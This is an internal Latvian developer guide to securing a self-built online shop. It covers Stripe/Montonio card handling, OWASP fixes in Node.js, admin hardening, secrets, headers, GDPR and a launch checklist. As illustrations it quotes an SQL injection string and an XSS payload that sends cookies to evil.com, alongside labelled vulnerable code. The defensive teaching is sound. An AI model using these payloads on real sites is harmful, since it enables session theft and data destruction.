# E-Commerce Drošība

**IEKŠĒJS FAILS — tikai izstrādātājam. Neklientam nerādīt, neiekļaut PDF.**
Klientam paredzēts teksts: `CLIENT_BRIEF.md`

---

## Īsā atbilde

**Pareizi uzbūvēts pats > WordPress + spraudņi.** Bet "pareizi" nozīmē konkrētas lietas.

Spraudņi (WooCommerce) tiek uzlauzti nevis tāpēc ka WooCommerce ir slikts, bet tāpēc ka:
- WordPress ir #1 mērķis pasaulē (60% no CMS tirgus)
- Veca spraudņa versija = publisks CVE ar exploit instrukciju
- Vidējā WordPress instalācija: 20+ spraudņi, daudzi neaktuāli

Tavs pašuzcelts veikals:
- Nav zināms uzbrucējiem (nav publiska CVE datu bāzes ieraksta)
- Mazāks kods = mazāka uzbrukuma virsma
- **BET:** ja kods ir nedrošs — nav neviena kas to labo automātiski

---

## 1. Lielākais risks — un kāpēc Stripe/Montonio to atrisina

### Kartes dati (PCI DSS)

Lielākais e-commerce drošības apdraudējums ir kartes datu nozagšana.

```
❌ Bīstamais variants:
  Klients ievada kartes numuru TAVĀ lapā →
  Dati atnāk uz TAVU serveri →
  Tu sūti uz Stripe

  Ja tavs serveris tiek uzlauzts = karte nozagta
  Tu esi atbildīgs = PCI DSS soda nauda €5000–100,000+

✓ Pareizais variants (ko Stripe/Montonio dara automātiski):
  Klients ievada kartes numuru STRIPE/MONTONIO iframe →
  Dati NEKAD neskar tavu serveri →
  Tu saņem tikai "payment_intent_id" = bezjēdzīga virkne uzbrucējam

  PCI atbildība = Stripe/Montonio (tiem ir PCI DSS Level 1 sertifikāts)
  Tava atbildība = minimāla (PCI SAQ A — vienkāršākā kategorija)
```

**Secinājums:** Izmantojot Stripe Payment Element vai Montonio redirect — kartes drošība ir atrisināta. Tu nekad nepieskarties kartei.

---

## 2. Kas PALIEK tavā atbildībā

Kad kartes risks ir atrisināts, paliek:

```
A) Klientu dati (vārdi, e-pasti, adreses) — jāaizsargā
B) Pasūtījumu vēsture — jāaizsargā
C) API atslēgas — jāglabā droši
D) Failu augšupielādes — jāvalidē
E) Formas — jāaizsargā pret SQL injection, XSS, CSRF
F) Autentifikācija (admin pieeja) — jānostiprina
```

---

## 3. OWASP Top 10 — konkrēti e-commerce riski un labojumi

### SQL Injection
**Risks:** Uzbrucējs ievada `'; DROP TABLE orders; --` formā

```js
// ❌ BĪSTAMI — nekad
db.query(`SELECT * FROM orders WHERE id = ${req.params.id}`);

// ✓ DROŠI — parameterizēti vaicājumi
db.query('SELECT * FROM orders WHERE id = ?', [req.params.id]);

// ✓ DROŠI — ORM (Prisma, Sequelize)
db.orders.findOne({ where: { id: req.params.id } });
```

### XSS (Cross-Site Scripting)
**Risks:** Uzbrucējs saglabā `<script>document.location='evil.com?c='+document.cookie</script>` kā produkta nosaukumu

```js
// ❌ BĪSTAMI
res.send(`<h1>${product.name}</h1>`);

// ✓ DROŠI — escape output
const escape = (str) => str
  .replace(/&/g, '&amp;')
  .replace(/</g, '&lt;')
  .replace(/>/g, '&gt;')
  .replace(/"/g, '&quot;');

res.send(`<h1>${escape(product.name)}</h1>`);

// ✓ VAI izmantot templating engine (Handlebars, Nunjucks) — auto-escape
```

```js
// Content Security Policy header — bloķē inline scripts
app.use((req, res, next) => {
  res.setHeader('Content-Security-Policy',
    "default-src 'self'; script-src 'self' https://js.stripe.com; frame-src https://js.stripe.com"
  );
  next();
});
```

### CSRF (Cross-Site Request Forgery)
**Risks:** Ļaunprātīga lapa izsauc tavu `/api/order/delete` kā autentificēts lietotājs

```js
// ✓ CSRF token visos formos
const csrf = require('csurf');
app.use(csrf({ cookie: true }));

// Formā:
// <input type="hidden" name="_csrf" value="<%= csrfToken() %>">

// API: pieprasi custom header (browser nevar to pievienot cross-origin)
app.use('/api', (req, res, next) => {
  if (req.headers['x-requested-with'] !== 'XMLHttpRequest') {
    return res.sendStatus(403);
  }
  next();
});
```

### Mass Assignment
**Risks:** Klients sūta `{ price: 0.01, status: "admin" }` un serveris to akceptē

```js
// ❌ BĪSTAMI
const order = await db.orders.create(req.body);

// ✓ DROŠI — whitelist tikai atļautie lauki
const { photo_ids, customer_email, customer_name } = req.body;
const order = await db.orders.create({
  photo_ids,
  customer_email,
  customer_name,
  total: calculateTotal(photo_ids), // ← servera pusē, nevis no req.body
  status: 'pending',                // ← fiksēts, nevis no req.body
});
```

### Insecure File Upload
**Risks:** Klients augšupielādē `shell.php` kā "attēlu" un izpilda servera komandas

```js
const multer  = require('multer');
const sharp   = require('sharp');

// ✓ Validēt MIME type (ne tikai paplašinājumu)
const upload = multer({
  fileFilter: (req, file, cb) => {
    const allowed = ['image/jpeg', 'image/png', 'image/webp'];
    if (!allowed.includes(file.mimetype)) {
      return cb(new Error('Atļauts tikai JPEG, PNG, WebP'));
    }
    cb(null, true);
  },
  limits: { fileSize: 50 * 1024 * 1024 } // 50MB max
});

// ✓ Vienmēr pārapstrādāt ar Sharp — iznīcina jebkādu iegultu kodu
app.post('/upload', upload.single('photo'), async (req, res) => {
  // Sharp pārapstrāde = pat ja fails bija bīstams, output ir tīrs JPEG
  const safe = await sharp(req.file.buffer)
    .jpeg({ quality: 90 })
    .toBuffer();
  // Saglabāt safe, nevis req.file.buffer
});
```

---

## 4. Admin paneļa drošība

### Autentifikācija
```js
// ✓ bcrypt paroles hash (nav MD5, nav SHA1)
const bcrypt = require('bcrypt');
const hash   = await bcrypt.hash(password, 12); // salt rounds = 12

// ✓ Pārbaude
const valid = await bcrypt.compare(inputPassword, storedHash);
```

### Rate limiting (brute force aizsardzība)
```js
const rateLimit = require('express-rate-limit');

// Login endpoint: max 5 mēģinājumi 15 minūtēs
app.use('/admin/login', rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 5,
  message: 'Pārāk daudz mēģinājumu. Mēģini pēc 15 minūtēm.',
}));

// Checkout endpoint: max 10 pasūtījumi stundā no viena IP
app.use('/api/checkout', rateLimit({
  windowMs: 60 * 60 * 1000,
  max: 10,
}));
```

### Session drošība
```js
app.use(session({
  secret: process.env.SESSION_SECRET, // ≥32 random chars
  resave: false,
  saveUninitialized: false,
  cookie: {
    httpOnly: true,   // JS nevar lasīt cookie
    secure:   true,   // tikai HTTPS
    sameSite: 'lax',  // CSRF aizsardzība
    maxAge:   8 * 60 * 60 * 1000, // 8 stundas
  }
}));
```

---

## 5. API atslēgu drošība

```bash
# ✓ .env failā — nekad hardcode kodā
STRIPE_SECRET_KEY=sk_live_...
MONTONIO_SECRET_KEY=...
SESSION_SECRET=xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx

# ✓ .gitignore — OBLIGĀTI
echo ".env" >> .gitignore
echo ".env.production" >> .gitignore
```

```js
// ✓ Pārbaudīt ka visi obligātie env vars ir norādīti pie startup
const required = ['STRIPE_SECRET_KEY', 'MONTONIO_ACCESS_KEY', 'SESSION_SECRET'];
for (const key of required) {
  if (!process.env[key]) {
    throw new Error(`Missing required env var: ${key}`);
  }
}
```

**Ja nejauši publicē atslēgu uz GitHub:**
1. Tūlīt rotēt atslēgu Stripe/Montonio dashboard (vecā atslēga kļūst nederīga)
2. `git filter-branch` vai BFG Repo-Cleaner lai izdzēstu no vēstures
3. GitHub "Secret scanning" brīdinājumu ignorēt nedrīkst

---

## 6. HTTPS un drošības headeri

```js
const helmet = require('helmet'); // npm install helmet

app.use(helmet()); // Automātiski uzstāda ~12 drošības headerus

// Ietver:
// X-Content-Type-Options: nosniff
// X-Frame-Options: DENY
// Strict-Transport-Security: max-age=31536000
// X-XSS-Protection: 1; mode=block
```

**SSL sertifikāts:**
- Let's Encrypt (bezmaksas) + auto-renew
- Hosting panelis (DigitalOcean, Ploi.io) to uzstāda automātiski
- Pārbaudīt: `ssllabs.com/ssltest` → mērķis: A+ vērtējums

---

## 7. Klientu datu aizsardzība (GDPR)

```js
// Saglabāt tikai to, kas vajadzīgs
// ❌ orders.customer_phone  ← ja nav vajadzīgs, nesaglabā
// ✓  orders.customer_email + orders.shipping_address

// Šifrēt sensitīvus datus (ja saglabā vairāk)
const crypto = require('crypto');
const key = Buffer.from(process.env.ENCRYPTION_KEY, 'hex'); // 32 bytes

function encrypt(text) {
  const iv = crypto.randomBytes(16);
  const cipher = crypto.createCipheriv('aes-256-cbc', key, iv);
  return iv.toString('hex') + ':' + cipher.update(text, 'utf8', 'hex') + cipher.final('hex');
}
```

**GDPR minimums e-commerce:**
- Privacy Policy (obligāts, katram projektam)
- Cookie consent (ja izmanto tracking/analytics)
- Datu dzēšanas iespēja pēc pieprasījuma
- Klientu dati netiek nodoti trešajām personām bez piekrišanas

---

## 8. Pirms publicēšanas — drošības checklist

### Kods
- [ ] Visi DB vaicājumi: parameterizēti (nav string concatenation)
- [ ] Visi lietotāja ievades: validēti un sanitizēti
- [ ] Failu augšupielāde: MIME type validācija + Sharp pārapstrāde
- [ ] Admin parole: bcrypt hash (salt ≥10)
- [ ] Rate limiting: login + checkout endpointi
- [ ] CSRF tokens: visos formos
- [ ] `.env` failā: VISAS atslēgas (nav hardcoded)
- [ ] `.gitignore`: `.env` iekļauts

### Infrastruktūra
- [ ] HTTPS: SSL sertifikāts uzstādīts un auto-renew ieslēgts
- [ ] `helmet` npm pakotne: drošības headeri
- [ ] Server: nav atvērti nevajadzīgi porti (tikai 80, 443, 22)
- [ ] SSH: atslēgu autentifikācija (ne parole), root login atspējots
- [ ] DB: nav pieejams no publiskā interneta (tikai localhost vai VPC)
- [ ] Backup: DB backup reizi dienā uz citu lokāciju

### Maksājumi
- [ ] Webhook: signatūra verificēta (JWT vai HMAC)
- [ ] Summa: aprēķināta server-side, nekad no req.body
- [ ] Idempotency: duplicate webhook neapstrādā divreiz
- [ ] Test mode: pārbaudīts ar sandbox pirms production

### Monitoring
- [ ] Webhook health: Uptime Robot uzrauga `/webhook/health`
- [ ] Error logging: kļūdas logē (ne console.log — Sentry vai pats)
- [ ] Failed login: logē IP un brīdina pie ≥10 mēģinājumiem

---

## 9. Salīdzinājums ar spraudņiem

| | WordPress + WooCommerce | Pašuzcelts (pareizi) |
|--|------------------------|----------------------|
| Kartes drošība | Stripe spraudnis (labi) | Stripe API (tāpat) |
| SQL injection | WooCommerce aizsargā | Tava atbildība |
| Atjauninājumi | Automātiski | Tava atbildība |
| Zināmie CVE | Daudz (publiski) | Nav (nav zināms uzbrucējiem) |
| Servera piekļuve | Shared hosting riski | Tava kontrole |
| Vidējais hack cēlonis | Vecs spraudnis/theme | Nedrošs kods |
| PCI atbilstība | Stripe rūpējas | Stripe rūpējas (tāpat) |

**Godīgais kopsavilkums:**
Spraudņi tiek uzlauzti caur *zināmām* ievainojamībām (CVE). Pats uzcelts kods var tikt uzlauzts caur *nezināmām* kļūdām ko tu ieviesi. Risks ir atšķirīgs, ne vienāds. Ja ievēro šo failu — pašuzcelts ir drošs.
